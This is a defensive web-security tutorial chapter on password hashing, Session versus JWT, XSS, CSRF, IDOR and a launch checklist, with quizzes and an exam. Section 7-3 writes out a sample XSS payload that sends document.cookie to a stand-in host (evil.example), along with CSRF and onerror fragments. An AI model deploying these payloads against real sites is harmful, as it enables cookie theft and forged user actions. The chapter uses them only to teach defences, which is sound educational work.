---
title: 'Login, Permissions & Security'
order: 7
level: 3
minutes: 24
summary: 'Start with how passwords should be stored and build a complete model of authentication and authorization: weigh Session against Token, identify and defend against XSS, CSRF, and injection, and finish with a security checklist you can tick through to protect user data.'
---

:::note[📌 Chapter Overview]
Once a website starts remembering users, it also takes on the responsibility of safeguarding their data. As soon as accounts, passwords, and permissions enter the picture, one careless overlook can turn a carefully built service into a door full of holes. This chapter walks through the full chain of authentication and authorization: how passwords are safely stored with hashing, whether login state should be kept in a Session or a Token, how attacks such as XSS and CSRF happen and how to block them, and finally a pre-launch security checklist. By the end you will understand that "being able to log in" is only the starting point; "logging in safely" is the goal.
:::

## 7-1 Storing Accounts and Passwords

The most common beginner mistake is saving users' passwords verbatim in the database. If the database leaks, everyone's passwords are exposed outright; worse, many people reuse the same password across sites, so the damage spreads to other services. Therefore, **storing passwords in plaintext is absolutely forbidden**.

| Approach | Description | Security |
| --- | --- | --- |
| Plaintext | Storing the raw `password` | Extremely dangerous; a leak means total compromise |
| Fast hashing (MD5, SHA-256) | One-way transformation, but too fast and brute-forceable | Insufficient, obsolete |
| Slow hashing (bcrypt, Argon2, scrypt) | Designed for passwords, deliberately slow and automatically salted | Recommended today |

**Hashing** is a one-way function: it turns a password into a fixed-length digest that cannot be reversed back to the original. At login you do not "decrypt" the stored password; you hash the password just entered and compare it with the stored digest.

Modern password hashing adds two crucial designs:

- **Salt**: a random value mixed into each password before hashing, so two identical passwords produce different digests and attackers cannot crack all accounts at once with a precomputed "rainbow table". Functions like bcrypt handle salting automatically; do not implement it yourself.
- **Cost factor**: deliberately tuning the computational difficulty so cracking remains expensive as hardware improves, e.g. bcrypt's `cost = 12`.

```js
import bcrypt from 'bcrypt';
const hash = await bcrypt.hash(plainPassword, 12);  // Register: store hash, never plaintext
const ok = await bcrypt.compare(plainPassword, hash); // Login: compare input with digest
```

Beyond storage, the login flow itself needs basic protections: require passwords of at least 8–12 characters, limit attempts in a short window (**rate limiting**) against brute force, use time-limited one-time links for password resets, and never write passwords into logs or return them to the frontend.

:::tip[💡 Tip]
Never design your own hashing algorithm or salt manually; use a mature, widely reviewed library such as bcrypt or Argon2. The only criterion is "verification can compare, and nobody can easily reverse it" — leave the specialty to dedicated tools.
:::

:::warning[⚠️ Common mistakes]
Hashing passwords directly with MD5 or SHA-256 because "unreadable means safe". General-purpose hashes are fast enough to try hundreds of millions of guesses per second, so a leak is nearly as bad as plaintext. Also never print user passwords in error messages or logs; debugging convenience can cost you a confidentiality breach.
:::

:::example[📝 Example 1: Designing the password flow for registration and login]
**Problem**: Describe how passwords should be handled in "member registration" and "member login", and state what should be stored in the database.

**Steps**:

1. Registration: the backend validates password length and complexity, then calls `bcrypt.hash(password, 12)` to produce a digest.
2. Store `email` and `password_hash` in the database; discard the plaintext immediately — do not store, log, or return it.
3. Login: look up `password_hash` by email; if no account exists, return a generic error.
4. Call `bcrypt.compare(enteredPassword, password_hash)` and issue a login credential only on a match.

**Solution**: The database stores only the salted slow-hash digest. Login is "re-hash and compare", not decryption, so even a database leak makes recovering original passwords extremely difficult.
:::

:::example[📝 Example 2: Comparing the impact of a leak]
**Problem**: Site A stores plaintext passwords, site B uses MD5, and site C uses bcrypt (cost 12). All three leak at once. Compare how hard it is for an attacker to obtain passwords.

**Steps**:

1. Site A: no computation needed; every credential is exposed immediately and can be tried on other sites.
2. Site B: MD5 is extremely fast; with rainbow tables and GPU brute force, most common passwords are recovered quickly.
3. Site C: bcrypt deliberately takes time per comparison and salts each entry separately, so bulk table attacks fail and cracking cost is very high.

**Solution**: Protection strength is C far above B, and B above A. Choosing the right slow hash buys users time to respond even when a leak is unavoidable.
:::

:::quiz[🧠 Quiz 7-1]
**1. Why shouldn't passwords be stored in plaintext in the database?**
- [x] A database leak exposes every password at once and may also harm users' other accounts
- [ ] Plaintext uses too much disk space
- [ ] Databases cannot store strings

> Explanation: Plaintext offers no protection at all, so a leak means total compromise; password reuse spreads the damage to other services.

**2. What is the correct way to verify a password at login?**
- [x] Compute the same slow hash of the entered password and compare it with the stored digest
- [ ] Decrypt the stored digest back to plaintext and compare
- [ ] Compare only the lengths of the two strings

> Explanation: Hashing is one-way and cannot be decrypted; re-hashing and comparing is the right approach.

**3. Which is the currently recommended password storage scheme?**
- [x] A slow hash such as bcrypt or Argon2 with automatic salting
- [ ] MD5 with a fixed prefix
- [ ] SHA-256 stored without a salt

> Explanation: Slow hashes are deliberately expensive and salt each password, resisting brute force and rainbow tables; MD5 and SHA-256 are too fast.
:::

## 7-2 Session and Token

Once the password is verified, the server needs to "remember" who the user is on subsequent requests. HTTP is stateless, with each request independent, so a mechanism is needed to carry login state — most commonly a Session or a Token.

| Aspect | Session | Token (e.g. JWT) |
| --- | --- | --- |
| Where state lives | Server keeps state; browser holds only a Session ID | State encoded in the Token; server can verify statelessly |
| How it is carried | Automatically sent in an HttpOnly Cookie | Usually in an `Authorization` header or Cookie |
| Logout / revocation | Deleting the server-side Session invalidates it immediately | Hard to revoke a single token without extra bookkeeping |
| Best for | Typical site backends, traditional server-side rendering | Microservices, cross-domain, mobile and decoupled frontends |

**Session** flow: after a successful login, the server generates a random Session ID, stores "which user this ID maps to" on the server (memory or database), and sends it to the browser via `Set-Cookie`. The browser then attaches the Cookie automatically on every request, and the server looks up the identity. Three Cookie attributes matter:

- `HttpOnly`: JavaScript cannot read it, reducing XSS theft risk.
- `Secure`: transmitted only over HTTPS.
- `SameSite=Lax` or `Strict`: restricts cross-site requests from carrying the Cookie, mitigating CSRF (see 7-3).

**Token** most commonly takes the form of JWT (JSON Web Token), composed of `header.payload.signature`. The server verifies the signature with a secret key without a lookup. However, a JWT payload is only *encoded*, not *encrypted*, so anyone can read it — **never put passwords or personal data inside**; also set a sensible expiry, and for immediate logout pair it with a blocklist or short lifetimes plus a refresh token.

:::tip[💡 Tip]
For an ordinary website, prefer "Session ID in an `HttpOnly` + `Secure` + `SameSite` Cookie": simple to implement, supports immediate logout, and keeps credentials out of JavaScript's reach. Move to Token-based designs only when you genuinely need cross-domain or multi-service support.
:::

:::warning[⚠️ Common mistakes]
Storing a JWT in `localStorage`. Any frontend code — including third-party packages or XSS-injected scripts — can read it, and a stolen token can be used to impersonate the user for a long time. An HttpOnly Cookie is out of scripts' reach. Another common error is omitting an expiry time, leaving the credential effectively permanent.
:::

:::example[📝 Example 1: Designing the Cookie settings after login]
**Problem**: After a successful login the backend issues a Session ID. Write a secure `Set-Cookie` header and explain each attribute.

**Steps**:

1. Generate a high-entropy random Session ID and record "ID → user ID" plus an expiry on the server.
2. Set `HttpOnly` so JavaScript cannot read it.
3. Set `Secure` so it travels only over HTTPS, and `SameSite=Lax` to prevent cross-site misuse.

**Solution**:

```http
Set-Cookie: sid=<random-string>; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=86400
```

The browser now carries the credential automatically, frontend scripts cannot touch it, and both transport and cross-site behavior are protected.
:::

:::example[📝 Example 2: Choosing between Session and Token]
**Problem**: Two scenarios: (A) a single-domain reading-notes site with an admin backend; (B) a system with one frontend, multiple microservices, and a mobile app. Recommend an approach for each and explain why.

**Steps**:

1. (A) Single domain, needing immediate logout and simple access control: Session + HttpOnly Cookie is simplest and safest.
2. (B) Multiple services must each verify identity and may not share a Session store; signed Tokens suit stateless verification and cross-platform transport.
3. (B) still requires short lifetimes, safe storage (secure storage on the app, preferably HttpOnly Cookie on the web), and a revocation plan.

**Solution**: (A) Session; (B) Token — but both must implement security attributes, expiry, and revocation. There is no "use it and you're automatically safe" option.
:::

:::quiz[🧠 Quiz 7-2]
**1. Which Cookie attribute prevents JavaScript from reading a Session ID?**
- [x] `HttpOnly`
- [ ] `Secure`
- [ ] `SameSite`

> Explanation: `HttpOnly` lets the browser attach the Cookie automatically to HTTP requests while keeping it inaccessible through `document.cookie`.

**2. Which statement about a JWT's payload is correct?**
- [x] It is encoded, not encrypted, so passwords and sensitive personal data must not go in it
- [ ] It is encrypted, so passwords can be stored safely
- [ ] It cannot be read by the browser

> Explanation: Anyone can decode a JWT payload; the signature only guarantees it has not been tampered with, so no secrets belong there.

**3. Why is storing a Token in `localStorage` discouraged for ordinary websites?**
- [x] XSS or malicious scripts can read it directly and steal it
- [ ] Browsers do not support `localStorage`
- [ ] It disables HTTPS

> Explanation: `localStorage` is fully open to frontend JavaScript; with XSS, the credential is effectively handed to the attacker.
:::

## 7-3 Common Attacks: XSS, CSRF, and Injection

Even with login in place, you must defend against attackers meddling "between the user and the site". The three most common web attacks target different weaknesses:

| Attack | Cause | Main defense |
| --- | --- | --- |
| XSS (Cross-Site Scripting) | User input is executed as HTML/JavaScript | Output encoding, CSP, avoid `innerHTML` |
| CSRF (Cross-Site Request Forgery) | Browser automatically attaches cookies, letting a cross-site request impersonate a logged-in user | `SameSite` Cookie, CSRF Token, state changes via POST |
| SQL injection | Input is concatenated into SQL syntax | Parameterized queries (Chapter 6) |

**XSS** typically occurs on a comment board: if the backend embeds comment content verbatim into the page and an attacker posts `<script>fetch('https://evil.example?c='+document.cookie)</script>`, every viewer's browser executes that script, potentially stealing data or acting on their behalf. The core defense is **output encoding**: convert `<`, `>`, `"`, and similar characters into entities so they display only as text. If some HTML must be allowed (e.g. a rich-text editor), sanitize with an allowlist (such as DOMPurify) and set a CSP limiting permitted script sources.

**CSRF** exploits the fact that "browsers automatically attach cookies for the target site". A user logged into a bank visits a malicious page that secretly submits a transfer form to the bank API; the browser attaches the Cookie and the bank mistakes it for the user's own action. Defenses include `SameSite=Lax` or `Strict` on Cookies, embedding a fresh random CSRF Token in forms for the server to verify, and making data-changing endpoints accept only POST/PATCH/DELETE — never GET.

:::tip[💡 Tip]
Make "output encoding" your default action: encode any string coming from users, the database, or third-party APIs before placing it in HTML. Framework template syntax (React's `{}`, common template engines' `{{ }}`) usually encodes by default; do not deliberately bypass it with `innerHTML` or `dangerouslySetInnerHTML`.
:::

:::warning[⚠️ Common mistakes]
Thinking that stripping `<script>` on input blocks XSS. Attackers bypass blacklists with mixed case, event attributes like `onerror`, or encoding; the correct moment is **encoding at the output position according to context**. Another frequent error is making "delete account" a `GET /delete?id=1`, so a mere link or image can trigger it.
:::

:::example[📝 Example 1: Fixing XSS on a comment board]
**Problem**: A comment board displays comments directly via `innerHTML += '<p>' + comment + '</p>'`. Explain the risk and write a safe fix.

**Steps**:

1. If `comment` contains `<img src=x onerror=...>`, the browser treats it as a real element and executes the script.
2. Switch to `textContent` or create a text node so input is always treated as plain text.
3. For batch rendering, likewise encode before insertion rather than concatenating HTML strings.

**Solution**:

```js
const p = document.createElement('p');
p.textContent = comment; // text only, tags are not parsed
list.appendChild(p);
```

Together with server-side output encoding and CSP, even malicious tags are merely displayed as text and never executed.
:::

:::example[📝 Example 2: Defending a transfer API against CSRF]
**Problem**: A transfer endpoint `POST /api/transfer` relies only on a Session Cookie. Propose two layers of defense and explain why GET must not be used.

**Steps**:

1. Set the Session Cookie to `SameSite=Lax` (or even `Strict`) to block most cross-site automatic attachment.
2. Embed a one-time CSRF Token in the page and send it in an `X-CSRF-Token` header on transfer; the server validates it.
3. A transfer changes state; if it used GET, a malicious page could trigger it with a single `<img src=".../api/transfer?to=evil">`.

**Solution**: `SameSite` Cookie plus CSRF Token form two layers of defense, together with the rule "GET only reads, writes use non-GET", preventing sensitive actions under the user's name without their knowledge.
:::

:::quiz[🧠 Quiz 7-3]
**1. What is the core principle for preventing XSS?**
- [x] Encode according to context when outputting to the page, treating user input as text rather than code
- [ ] Only strip the string `<script>` from input
- [ ] Store all data in Cookies

> Explanation: Blacklists are easily bypassed; output encoding ensures input is never parsed as executable content in the browser — the fundamental solution.

**2. Which browser behavior does CSRF mainly exploit?**
- [x] Automatically attaching the target site's Cookie to requests sent there
- [ ] Automatically hashing passwords with MD5
- [ ] Refusing HTTPS connections

> Explanation: The attacker need not obtain the Cookie; simply inducing the logged-in browser to send a request makes it carry the credential.

**3. Which helps defend against CSRF?**
- [x] Setting `SameSite` Cookies and verifying a CSRF Token
- [ ] Changing the transfer endpoint to GET
- [ ] Hiding the submit button in the frontend

> Explanation: `SameSite` restricts cross-site Cookie attachment and a CSRF Token requires the request to originate from a page on your own site; hiding a frontend button provides no protection.
:::

## 7-4 Security Checklist

Security is not a single feature but a set of habits. Rather than relying on memory, collect what must be checked before launch into a checklist, tick it through, and review it again after every major change.

| Area | Check item | Why it matters |
| --- | --- | --- |
| Transport | HTTPS and HSTS enabled site-wide | Prevents interception of passwords and credentials in transit |
| Authentication | Slow password hashing, login rate limiting | Resists leaks and brute force |
| Authorization | Every endpoint checks "does this logged-in user have permission?" | Prevents unauthorized reads/writes of others' data (IDOR) |
| Credentials | HttpOnly, Secure, SameSite, expiry, revocation | Reduces theft and impersonation risk |
| Input/output | Parameterized SQL, output encoding, CSP | Blocks injection and XSS |
| Configuration | Secrets in environment variables, least privilege, dependency updates | Reduces known vulnerabilities and exposure |

**Authentication** and **authorization** are the two most often confused: the first confirms "who you are", the second decides "what you may do". A successful login completes only authentication; if `GET /api/posts/42` does not check whether that post belongs to the current user, anyone can edit someone else's post — a vulnerability called **IDOR (Insecure Direct Object Reference)**.

Do not overlook logs and monitoring either: record abnormal logins, permission denials, and errors, but **never log passwords, Tokens, or full personal information**; also update packages regularly, back up data, and enable multi-factor authentication for administrator accounts.

:::tip[💡 Tip]
Route all write endpoints through one shared "verify identity + check authorization" middleware instead of writing it separately in every route. Centralization prevents the most common privilege oversight — "forgot to check on the new endpoint" — and makes later tightening uniform.
:::

:::warning[⚠️ Common mistakes]
Assuming "there is login, so it is safe" and checking only login status without permissions, letting ordinary members call admin APIs or read others' data. Another common error is hardcoding secrets into code and leaving dependencies unupdated, turning known vulnerabilities into ready-made entry points.
:::

:::example[📝 Example 1: Auditing an endpoint for security]
**Problem**: `DELETE /api/posts/:id` currently checks only "is the user logged in?". Identify the vulnerability and add an authorization check.

**Steps**:

1. Verifying login alone means any member can pass another user's post ID and delete it — an IDOR privilege escalation.
2. Look up the post's `user_id` and compare it with `req.session.userId`.
3. If they differ, return `403 Forbidden`; if they match, delete using a parameterized statement for `id`.

**Solution**:

```js
router.delete('/api/posts/:id', requireLogin, (req, res) => {
  const post = getPost(req.params.id);            // uses a parameterized query internally
  if (!post) return res.status(404).json({ error: 'Post not found' });
  if (post.user_id !== req.session.userId) return res.status(403).json({ error: 'Forbidden' });
  deletePost(req.params.id);
  res.status(204).end();
});
```

Only with both authentication and authorization in place does "logged in" not become "free to do anything".
:::

:::example[📝 Example 2: Investigating a leak incident]
**Problem**: A site discovers a config file was accidentally committed and large amounts of plaintext passwords appear in logs. List at least three immediate actions and two root-cause fixes.

**Steps**:

1. Immediately rotate all potentially exposed keys, database passwords, and API keys, and notify affected users to reset passwords.
2. Remove password output from logs, clean existing records, and revoke suspicious Sessions/Tokens.
3. Remove the accidentally committed secret from version history (rewrite history if necessary) and review access logs.
4. Root fixes: store passwords with bcrypt/Argon2, move all secrets to environment variables, and add `.gitignore` plus pre-commit checks.

**Solution**: Stop the bleeding first (rotate, revoke, notify), then close the root causes (slow hashing, environment variables, log masking, process safeguards) so the same incident cannot recur.
:::

:::quiz[🧠 Quiz 7-4]
**1. What is the difference between "authentication" and "authorization"?**
- [x] Authentication confirms identity; authorization decides permitted actions
- [ ] They mean exactly the same thing
- [ ] Authorization happens only at registration

> Explanation: Authentication answers "who are you?", authorization answers "may you do this?" — authorization must still be checked after login.

**2. What is it called when an ordinary member can read another user's private post by editing the URL's ID?**
- [x] IDOR / unauthorized access (privilege escalation)
- [ ] SQL injection
- [ ] Cache invalidation

> Explanation: The endpoint trusts the object ID in the request without checking whether the object belongs to the current user.

**3. Which must NOT be written to server logs?**
- [x] Users' plaintext passwords and login Tokens
- [ ] Request status codes
- [ ] The time an error occurred

> Explanation: Logs are widely retained and forwarded, so writing credentials creates another leak point; record enough to debug while filtering secrets.
:::

:::try[🧪 Try it]
Write a "security self-check table" for your own project: confirm whether passwords are hashed with bcrypt, whether Cookies carry `HttpOnly; Secure; SameSite`, whether every write endpoint checks authorization, whether all SQL is parameterized, and whether secrets live in environment variables. Then deliberately use a second user's account to call an API that modifies someone else's data and verify the server really returns 403.
:::

:::challenge[🔥 Challenge]
Design a complete permission matrix for the "reading-notes sharing site": list three roles — guest, ordinary member, administrator — against five operations: view posts, create a post, edit your own post, delete any post, and manage members. Mark which roles may perform which actions, and describe how backend middleware should enforce these rules uniformly so no endpoint can miss a check.
:::

:::key[🔑 Key terms]
**Hashing**: a one-way operation turning data into a fixed-length digest. **Salt**: a random value mixed into each password before hashing to defeat rainbow tables. **Slow hash**: bcrypt, Argon2, and similar hashes deliberately expensive and built for passwords. **Session**: a mechanism where the server holds login state and the browser carries a Session ID. **Token**: a credential carrying identity information and a signature, such as JWT. **HttpOnly / Secure / SameSite**: three key Cookie protection attributes. **XSS**: a vulnerability where malicious script is injected into and executed by a page. **CSRF**: a vulnerability where a cross-site request impersonates a logged-in user. **Output encoding**: converting special characters so they display as text. **CSP**: a header restricting which resources a page may load and execute. **Authentication / Authorization**: verifying identity / deciding permissions. **IDOR**: unauthorized access caused by not checking object ownership. **Rate limiting**: limiting requests per unit time to resist brute force.
:::

:::exam[🏆 Chapter 7 exam]
**1. What is the most appropriate way to store user passwords?**
- [x] Store a digest produced by a slow hash such as bcrypt or Argon2 with automatic salting
- [ ] Store plaintext so passwords can be recovered
- [ ] Hash with MD5, since it is irreversible

> Explanation: Slow hashes are deliberately expensive and salted, resisting brute force and rainbow tables; plaintext and MD5 both fail the requirement.

**2. What is the correct flow for verifying a password at login?**
- [x] Re-hash the entered password and compare with the stored digest
- [ ] Decrypt the digest back to plaintext and compare
- [ ] Compare the character counts of the two

> Explanation: Hashing is one-way and cannot be decrypted; re-computing and comparing is the only valid approach.

**3. Which statement about Session and Token is correct?**
- [x] Session state lives on the server, while JWT encodes identity information inside the credential
- [ ] Both must put the password in the payload
- [ ] Session needs no Cookie at all

> Explanation: Session relies on a server-side lookup with a browser-held ID; JWT verifies a signed payload — different mechanisms.

**4. Why is storing a JWT in `localStorage` discouraged?**
- [x] With XSS, frontend scripts can read it directly and steal it
- [ ] Browsers automatically compress and corrupt it
- [ ] HTTPS cannot work with `localStorage`

> Explanation: `localStorage` is fully open to JavaScript; once XSS occurs, the credential leaks. HttpOnly Cookie is preferred.

**5. What does the `Secure` attribute on a Cookie mean?**
- [x] Transmit only over an HTTPS encrypted connection
- [ ] Make it unreadable by JavaScript
- [ ] Block cross-site requests

> Explanation: `Secure` restricts the transport channel; `HttpOnly` blocks script reads and `SameSite` governs cross-site behavior.

**6. What is the most effective fundamental defense against XSS?**
- [x] Context-aware output encoding plus CSP
- [ ] Removing the literal `<script>` on the frontend
- [ ] Switching the database to PostgreSQL

> Explanation: Output encoding stops input from being parsed as code and is unaffected by blacklist bypass tricks; CSP adds a second line of defense.

**7. What browser behavior does CSRF mainly rely on?**
- [x] Requests to the target site automatically carry that site's Cookie
- [ ] Automatically running SQL queries
- [ ] Automatically upgrading to HTTPS

> Explanation: The attacker need not steal the Cookie; simply inducing the logged-in browser to send a request suffices to impersonate the user.

**8. Which combination effectively mitigates CSRF?**
- [x] `SameSite` Cookie plus server-side CSRF Token verification
- [ ] Switching transfers to GET
- [ ] Making passwords longer

> Explanation: Restricting cross-site Cookie attachment and requiring a random Token issued by your own site blocks forged requests.

**9. A logged-in member can read another user's private post by changing the URL's ID. What is this?**
- [x] Insufficient authorization / IDOR unauthorized access
- [ ] Password hashing too slow
- [ ] Improper image compression

> Explanation: Authentication confirms identity, but not checking resource ownership causes privilege escalation; endpoints must verify the owner or role.

**10. Which statement about security logs is correct?**
- [x] Record anomalies and errors, but filter out passwords, Tokens, and sensitive personal data
- [ ] Record every entered password in full for easier investigation
- [ ] Turn off all logging after launch to save space

> Explanation: Logs underpin monitoring and forensics but are themselves sensitive assets; record an appropriate amount with masking and protection.
:::
